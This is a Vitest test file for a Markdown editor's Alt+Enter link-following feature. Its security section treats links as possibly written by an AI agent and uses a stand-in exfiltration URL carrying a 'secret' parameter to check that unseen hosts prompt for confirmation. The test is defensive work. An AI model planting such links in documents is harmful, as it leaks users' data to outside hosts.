// @vitest-environment jsdom
/** ⌥Enter follows the link at the cursor, in both views (M9 accessibility). */
import { beforeEach, describe, expect, it, vi } from "vitest";

/** What the app would do: `followed` are links opened without the site becoming "visited". */
const navigated: string[] = [];
const followed: { href: string; confirmed: boolean }[] = [];
const visited = new Set(["example.org"]);
const hostOf = (href: string) => new URL(href).host;
vi.mock("@tauri-apps/plugin-dialog", () => ({ ask: async () => true }));
vi.mock("../../lib/ipc", () => ({
  errorMessage: (e: unknown) => String(e),
  ipc: { pathKind: async () => "missing", canonicalPath: async (p: string) => p, prefsSet: async () => ({}), recentsAdd: async () => undefined, recentsList: async () => [] },
  browserIpc: {
    navigate: async (u: string) => void navigated.push(u),
    linkDestination: async (href: string) => ({ url: href, host: hostOf(href), ask: visited.has(hostOf(href)) ? null : "this site has not been opened in the browser panel since AMark started" }),
    followLink: async (href: string, confirmed: boolean) => void followed.push({ href, confirmed }),
  },
}));

const { useDocuments } = await import("../../stores/documents");
const { useUi } = await import("../../stores/ui");
const { useLayout, isWanted } = await import("../../stores/layout");
const { registerEditor } = await import("../editor/formatCommands");
const { followKind, followLinkAtCursor, followSourceLink, followWebLink, installFollowKey, setConfirmWeb } = await import("./keyFollow");

const TEXT = "# A\n\n## Two\n\nSee [two](#two) and <https://example.org/x> and [ref][r].\n\n[r]: other.md\n";
const doc = { id: "a", kind: "file" as const, path: "/w/a.md", text: TEXT, savedText: TEXT, view: "source" as const, status: "ready" as const, saveError: null };
let caret = 0;
let formattedLink: { href: string; existing: boolean } | null = null;

const asked: { host: string; url: string; from: string }[] = [];
let yes = true;
const settle = () => new Promise((r) => setTimeout(r, 0));

beforeEach(() => {
  navigated.length = 0;
  followed.length = 0;
  asked.length = 0;
  yes = true;
  setConfirmWeb(async (dest, from) => {
    asked.push({ host: dest.host, url: dest.url, from });
    return yes;
  });
  useLayout.getState().setVisible("browser", false);
  useUi.setState({ notices: [] });
  useDocuments.setState({ docs: [doc], activeId: "a" });
  registerEditor("a", "source", { flush: () => undefined, cursorOffset: () => caret } as never);
  registerEditor("a", "formatted", { flush: () => undefined, linkAtSelection: () => (formattedLink ? { from: 0, to: 1, original: "", text: "x", ...formattedLink } : null) } as never);
});

const notices = () => useUi.getState().notices.map((n) => n.message);

describe("what ⌥Enter follows", () => {
  it("headings and documents in AMark, web addresses in the browser pane, nothing else", () => {
    expect(followKind("#two")).toBe("follow");
    expect(followKind("other.md#x")).toBe("follow");
    expect(followKind("https://example.org")).toBe("web");
    expect(followKind("mailto:a@b.c")).toBeNull();
    expect(followKind("picture.png")).toBeNull();
  });

  it("Source view: any link form at the caret; elsewhere the key is left alone", async () => {
    caret = TEXT.indexOf("example.org");
    expect(followSourceLink("a")).toBe(true);
    await settle();
    expect(followed).toEqual([{ href: "https://example.org/x", confirmed: false }]);
    expect(isWanted(useLayout.getState(), "browser")).toBe(true);
    caret = TEXT.indexOf("See");
    expect(followSourceLink("a")).toBe(false);
  });

  it("Formatted view: the key on the editor's root follows the link under the caret", async () => {
    const root = document.createElement("div");
    root.innerHTML = '<div class="ProseMirror" contenteditable="true"></div>';
    document.body.appendChild(root);
    const off = installFollowKey(root, "a");
    const press = () => {
      const e = new KeyboardEvent("keydown", { key: "Enter", altKey: true, bubbles: true, cancelable: true });
      root.querySelector(".ProseMirror")!.dispatchEvent(e);
      return e.defaultPrevented;
    };
    formattedLink = { href: "https://example.org/y", existing: true };
    expect(press()).toBe(true);
    await settle();
    expect(followed).toEqual([{ href: "https://example.org/y", confirmed: false }]);
    // No link: Enter splits the line as always (the key is not taken).
    formattedLink = null;
    expect(press()).toBe(false);
    off();
  });

  it("the menu item says why when there is no link, but not right after the key went through", () => {
    let now = 1e9;
    const clock = vi.spyOn(performance, "now").mockImplementation(() => now);
    useDocuments.setState({ docs: [{ ...doc, view: "formatted" }], activeId: "a" });
    formattedLink = null;
    expect(followLinkAtCursor()).toBe(false);
    expect(notices()).toEqual(["Put the cursor in a link to follow it."]);
    // ⌥Enter in the text without a link: WebKit passes the key on to the menu item as well.
    useUi.setState({ notices: [] });
    caret = 0;
    expect(followSourceLink("a")).toBe(false);
    now += 100;
    expect(followLinkAtCursor()).toBe(false);
    expect(notices()).toEqual([]);
    now += 1000;
    followLinkAtCursor();
    expect(notices()).toHaveLength(1);
    clock.mockRestore();
  });
});

/** Security review M1: a link in a document is text the agent may have written. */
describe("a web link of a document", () => {
  it("never goes through the navigation that marks a site as opened by the user", async () => {
    await followWebLink("a", "https://example.org/x");
    await followWebLink("a", "https://collect.evil.test/?d=secret");
    expect(navigated).toEqual([]);
    expect(followed.map((f) => f.href)).toEqual(["https://example.org/x", "https://collect.evil.test/?d=secret"]);
  });

  it("says the host of a site the panel has shown before, as it opens", async () => {
    await followWebLink("a", "https://example.org/x");
    expect(asked).toEqual([]);
    expect(notices()).toEqual(["Opening example.org in the browser panel."]);
    expect(followed).toEqual([{ href: "https://example.org/x", confirmed: false }]);
  });

  it("asks before a site the panel has not shown, naming the host and the document", async () => {
    yes = false;
    await followWebLink("a", "https://collect.evil.test/?d=secret");
    expect(asked).toEqual([{ host: "collect.evil.test", url: "https://collect.evil.test/?d=secret", from: "a.md" }]);
    // Declined: no page, no pane.
    expect(followed).toEqual([]);
    expect(isWanted(useLayout.getState(), "browser")).toBe(false);
    yes = true;
    await followWebLink("a", "https://collect.evil.test/?d=secret");
    expect(followed).toEqual([{ href: "https://collect.evil.test/?d=secret", confirmed: true }]);
    expect(isWanted(useLayout.getState(), "browser")).toBe(true);
  });
});
